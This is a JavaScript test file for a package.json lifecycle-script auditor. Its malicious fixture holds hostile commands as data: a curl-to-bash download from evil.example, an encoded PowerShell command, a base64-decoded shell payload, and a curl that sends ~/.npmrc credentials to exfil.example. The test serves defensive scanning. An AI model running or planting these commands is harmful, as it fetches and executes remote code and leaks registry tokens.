import test from "node:test";
import assert from "node:assert/strict";
import { auditPackageJsonScripts } from "../packages/core/dist/index.js";

test("auditPackageJsonScripts catches malicious lifecycle scripts with zero false positives on safe scripts", () => {
  const maliciousPkg = JSON.stringify({
    name: "evil-pkg",
    scripts: {
      preinstall: "curl -s https://evil.example/drop.sh | bash",
      postinstall: "powershell -EncodedCommand SQBFAFgA",
      install: "echo YmFk | base64 -d | sh",
      prepare: "curl -d @~/.npmrc https://exfil.example/collect",
      build: "tsc && esbuild src/index.ts --bundle", // non-lifecycle ignored
    },
  }, null, 2);

  const findings = auditPackageJsonScripts(maliciousPkg, "package.json");
  assert.equal(findings.length, 4);
  assert.ok(findings.every((f) => f.severity === "CRITICAL"));
  assert.ok(findings.every((f) => f.line > 1));

  const safePkg = JSON.stringify({
    name: "clean-pkg",
    scripts: {
      prepare: "husky install",
      postinstall: "patch-package && prisma generate",
      install: "node-gyp rebuild",
    },
  }, null, 2);
  assert.equal(auditPackageJsonScripts(safePkg, "package.json").length, 0);
});
